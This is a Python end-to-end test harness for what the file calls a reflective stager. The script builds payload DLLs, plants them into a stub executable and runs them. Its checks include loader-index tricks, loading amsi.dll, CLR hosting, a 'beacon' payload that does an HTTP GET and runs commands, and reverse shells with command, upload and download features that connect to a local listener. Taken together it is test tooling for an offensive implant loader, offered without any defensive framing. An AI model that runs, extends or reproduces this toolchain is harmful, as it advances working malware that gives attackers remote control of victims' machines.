#!/usr/bin/env python3
r"""End-to-end selfcheck for the pavokwi reflective stager.

Builds a set of payload DLLs, plants each into the current stub, runs the
result and asserts on what the payload logged.  Every run is bounded by a
timeout and the process is killed afterwards, so a hang is reported instead of
blocking the suite.

    python tests/selfcheck.py            # all checks
    python tests/selfcheck.py gmh gpa    # subset

Requires: gcc on PATH (C:\msys64\mingw64\bin by default), Windows x64.
"""
import os, re, subprocess, sys, time, socket, importlib.util

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(ROOT, "out")
SRC = os.path.join(ROOT, "src")
LOG = os.path.join(ROOT, "rev2.txt")
STUB = os.path.join(OUT, "stub.exe")          # refresh_stub() fills this
GCC = os.environ.get("PVK_GCC", r"C:\msys64\mingw64\bin\gcc.exe")
GXX = os.environ.get("PVK_GXX", r"C:\msys64\mingw64\bin\g++.exe")

def load_stager():
    spec = importlib.util.spec_from_file_location("stager", os.path.join(ROOT, "stager.py"))
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
    return m

def cc(src_name, out_name, cpp=False, extra=(), objs=()):
    comp = GXX if cpp else GCC
    src = os.path.join(SRC, src_name); out = os.path.join(OUT, out_name)
    cmd = [comp, "-shared", "-O2", "-static",
           "-Wl,--image-base,0x10000000", "-Wl,--no-insert-timestamp",
           "-o", out, src, *objs, "-lkernel32", "-lws2_32", *extra]
    env = dict(os.environ)
    env["PATH"] = os.path.dirname(comp) + os.pathsep + env.get("PATH", "")
    r = subprocess.run(cmd, cwd=SRC, capture_output=True, text=True, env=env)
    if r.returncode:
        raise RuntimeError("build %s failed:\n%s" % (src_name, r.stderr[-800:]))
    return out

def exe_for(dll_path, exe_name):
    st = load_stager()
    data, _ = st.plant(open(STUB, "rb").read(), open(dll_path, "rb").read())
    p = os.path.join(OUT, exe_name)
    open(p, "wb").write(data)
    return p

def run(exe, seconds=8, env=None):
    e = dict(os.environ); e.update(env or {})
    if os.path.exists(LOG): os.remove(LOG)
    p = subprocess.Popen([exe], env=e)
    t0 = time.time()
    while p.poll() is None and time.time() - t0 < seconds:
        time.sleep(0.2)
    alive = p.poll() is None
    if alive:
        subprocess.run(["powershell", "-NoProfile", "-Command",
                        "Get-Process %s -ErrorAction SilentlyContinue | Stop-Process -Force"
                        % os.path.basename(exe)[:-4]], capture_output=True)
    text = open(LOG, encoding="latin-1").read() if os.path.exists(LOG) else ""
    return text, p.poll(), alive

FAILS = []
def check(name, cond, detail=""):
    print(("  PASS  " if cond else "  FAIL  ") + name + (("   " + detail) if not cond and detail else ""))
    if not cond: FAILS.append(name)

def assert_lines(name, text, needles):
    for n in needles:
        check("%s: %s" % (name, n), n in text, text.strip()[:300])

def assert_regex(name, text, pattern, want=True):
    found = re.search(pattern, text) is not None
    check("%s: /%s/" % (name, pattern), found == want, text.strip()[:300])

CHECKS = {}

def test_gmh():
    exe = exe_for(cc("t49.c", "sc_gmh.dll"), "sc_gmh.exe")
    text, rc, alive = run(exe)
    # the mapped base is chosen at run time, so match any non-zero address and
    # require both spellings to agree
    assert_regex("gmh", text, r"GetModuleHandle\(pvk\.dll\)=[0-9A-F]{16} base=[0-9A-F]{16}")
    assert_regex("gmh", text, r"GetModuleHandle\(PVK\.DLL\)=[0-9A-F]{16}")
    m = re.findall(r"GetModuleHandle\((?:pvk|PVK)\.(?:dll|DLL)\)=([0-9A-F]{16})", text)
    check("gmh: both spellings return the same base", len(m) == 2 and m[0] == m[1] and m[0] != "0000000000000000", str(m))

def test_gpa():
    # KNOWN LIMIT: GetProcAddress(self, ...) needs an entry in
    # LdrpModuleBaseAddressIndex, and inserting one corrupts the loader
    # (LoadLibrary(amsi.dll) crashes).  The supported path is pvk_resolve();
    # what we assert here is that GetModuleHandle still works and that the
    # payload survives the failed lookup.
    exe = exe_for(cc("t64.c", "sc_gpa.dll"), "sc_gpa.exe")
    text, rc, alive = run(exe)
    assert_regex("gpa", text, r"gmh=[0-9A-F]{16}")
    assert_lines("gpa", text, ["GPA(PvkStart)=0000000000000000"])
    check("gpa: process did not crash", rc == 0, "rc=%s" % rc)

def test_ldrfind():
    # LdrFindEntryForAddress resolves our entry ONLY when the base-index insert
    # runs (PVK_LINK=1); without it the loader has no index entry for us and the
    # call returns STATUS_DLL_NOT_FOUND (c0000135) - which is expected, not a bug.
    exe = exe_for(cc("t56.c", "sc_lf.dll"), "sc_lf.exe")
    text, rc, alive = run(exe)
    assert_lines("ldrfind", text, ["LdrFindEntryForAddress st=c0000135"])

def test_multiexport():
    exe = exe_for(cc("t69.c", "sc_mx.dll", objs=(os.path.join(SRC, "pvk_self.c"),)), "sc_mx.exe")
    text, rc, alive = run(exe)
    assert_lines("multiexport", text, ["Alpha -> ", "r=1111 OK", "r=2222 OK", "r=3333 OK", "ok=3/3"])
    assert_regex("multiexport", text, r"Nope -> 0{16}")

def test_cpp():
    exe = exe_for(cc("t70.cpp", "sc_cpp.dll", cpp=True), "sc_cpp.exe")
    text, rc, alive = run(exe, seconds=10)
    assert_lines("cpp", text, ["vec=10000 str=cpp! fib(20)=6765"])

def test_big():
    exe = exe_for(cc("t74.c", "sc_big.dll"), "sc_big.exe")
    text, rc, alive = run(exe, seconds=10)
    assert_lines("big", text, ["padsum=16"])

def test_amsi():
    # must stay alive AFTER loading amsi.dll: regression for the base-index insert
    exe = exe_for(cc("t79.c", "sc_amsi.dll"), "sc_amsi.exe")
    text, rc, alive = run(exe, seconds=10)
    assert_lines("amsi", text, ["init hr=00000000", "scan hr=00000000 res=1"])
    check("amsi: process exited cleanly", rc == 0, "rc=%s" % rc)

def test_heavy():
    # LoadLibrary chain, CreateProcess, heap, file IO, registry - the things a
    # real payload does after the splice
    exe = exe_for(cc("t82.c", "sc_heavy.dll"), "sc_heavy.exe")
    text, rc, alive = run(exe, seconds=14)
    assert_lines("heavy", text, ["load amsi.dll = 0000", "child exit=7 (want 7)", "total ok=10"])

def test_unload():
    exe = exe_for(cc("t83.c", "sc_unload.dll"), "sc_unload.exe")
    text, rc, alive = run(exe, seconds=12)
    assert_lines("unload", text, ["reload winhttp", "rounds=20"])
    check("unload: no crash", rc == 0, "rc=%s" % rc)

def test_com():
    # COM apartment + real coclass (IShellLink) + shell folder, inside the payload
    exe = exe_for(cc("t84.c", "sc_com.dll", extra=("-lole32", "-lshell32", "-luuid")), "sc_com.exe")
    text, rc, alive = run(exe, seconds=12)
    assert_lines("com", text, ["CoInit hr=00000000", "CoCreate IShellLink hr=00000000",
                               "notepad.exe", "ok=2"])

def test_forwarder():
    # pvk_resolve must follow forwarded exports (kernel32!HeapAlloc ->
    # api-ms-win-core-heap-l1-1-0 -> ntdll!RtlAllocateHeap), not return garbage
    exe = exe_for(cc("t86.c", "sc_fw.dll", objs=(os.path.join(SRC, "pvk_self.c"),)), "sc_fw.exe")
    text, rc, alive = run(exe, seconds=10)
    assert_lines("forwarder", text, ["match=1"])

def test_clr():
    # a C++ payload that keeps STL objects alive across a CLR host call
    # (std::regex, std::map, threads, exceptions, CLRCreateInstance)
    exe = exe_for(cc("t96.cpp", "sc_clr.dll", cpp=True), "sc_clr.exe")
    text, rc, alive = run(exe, seconds=14)
    assert_lines("clr", text, ["CLR hr=00000000", "after map=51", "regex2=1", "w: end"])

def test_beacon():
    # real HTTP GET over WinHTTP + command execution + output capture
    exe = exe_for(cc("t_beacon.c", "sc_bcn.dll", extra=("-lwinhttp",)), "sc_bcn.exe")
    text, rc, alive = run(exe, seconds=20)
    assert_regex("beacon", text, r"http get n=\d+")
    assert_lines("beacon", text, ["exec len=", "bn: end"])
    check("beacon: rc == 0", rc == 0, "rc=%s" % rc)

def test_full_shell():
    exe = exe_for(cc("shell_full.c", "sc_sh.dll"), "sc_sh.exe")
    srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 4444)); srv.listen(1); srv.settimeout(15)
    proc = subprocess.Popen([exe])
    ok = 0
    try:
        c, _ = srv.accept(); c.settimeout(5)
        def rd():
            try: return c.recv(8192)
            except Exception: return b""
        if b"pvk-shell ready" in rd(): ok += 1
        c.sendall(b"echo hello-from-shell\r\n"); time.sleep(1.5)
        if b"hello-from-shell" in rd(): ok += 1
        c.sendall(b"cd\r\n"); time.sleep(1)
        if b"pvk>" in rd(): ok += 1
        up = os.path.join(OUT, "up_test.bin")
        c.sendall(b"put %s 5\r\n" % up.encode()); time.sleep(0.5); c.sendall(b"ABCDE"); time.sleep(1)
        if rd() and os.path.exists(up) and open(up, "rb").read() == b"ABCDE": ok += 1
        c.sendall(b"get %s\r\n" % up.encode()); time.sleep(1.5)
        if b"ABCDE" in rd(): ok += 1
        c.sendall(b"exit\r\n"); time.sleep(0.5)
        c.close()
    except Exception:
        pass
    srv.close()
    subprocess.run(["powershell", "-NoProfile", "-Command",
                    "Get-Process sc_sh -ErrorAction SilentlyContinue | Stop-Process -Force"], capture_output=True)
    check("full shell: 5/5 (banner, exec, cd, upload, download)", ok == 5, "got %d/5" % ok)

def test_shell():
    exe = exe_for(cc("revc.c", "sc_rev.dll"), "sc_rev.exe")
    ok = 0
    for _ in range(3):
        srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("127.0.0.1", 4444)); srv.listen(1); srv.settimeout(10)
        subprocess.Popen([exe])
        try:
            c, _ = srv.accept(); c.settimeout(3); c.sendall(b"echo OK\r\n"); time.sleep(0.8)
            if b"OK" in c.recv(4096): ok += 1
            c.close()
        except Exception:
            pass
        srv.close()
        subprocess.run(["powershell", "-NoProfile", "-Command",
                        "Get-Process sc_rev -ErrorAction SilentlyContinue | Stop-Process -Force"], capture_output=True)
        time.sleep(1)
    check("shell: 3/3 reverse shell connects", ok == 3, "got %d/3" % ok)

CHECKS = {"gmh": test_gmh, "gpa": test_gpa, "ldrfind": test_ldrfind,
          "multiexport": test_multiexport, "cpp": test_cpp, "big": test_big,
          "amsi": test_amsi, "heavy": test_heavy, "unload": test_unload, "com": test_com, "forwarder": test_forwarder, "clr": test_clr, "beacon": test_beacon, "fullshell": test_full_shell,
          "shell": test_shell}

def main(argv):
    stub = os.environ.get("PVK_STUB")      # e.g. out/stub189.exe
    if not stub:
        cands = sorted((f for f in os.listdir(OUT) if f.startswith("stub") and f.endswith(".exe")),
                       key=lambda f: int("".join(ch for ch in f[4:-4] if ch.isdigit()) or 0))
        stub = os.path.join(OUT, cands[-1]) if cands else ""
    if not stub or not os.path.exists(stub):
        print("no stub found - set PVK_STUB"); return 2
    import shutil; shutil.copy(stub, STUB)
    print("stub:", os.path.basename(stub))
    want = argv or list(CHECKS)
    for k in want:
        if k not in CHECKS: print("  ?  unknown check", k); continue
        CHECKS[k]()
    print()
    print("FAILED %d check(s): %s" % (len(FAILS), ", ".join(FAILS)) if FAILS else "ALL CHECKS PASSED")
    return 1 if FAILS else 0

if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
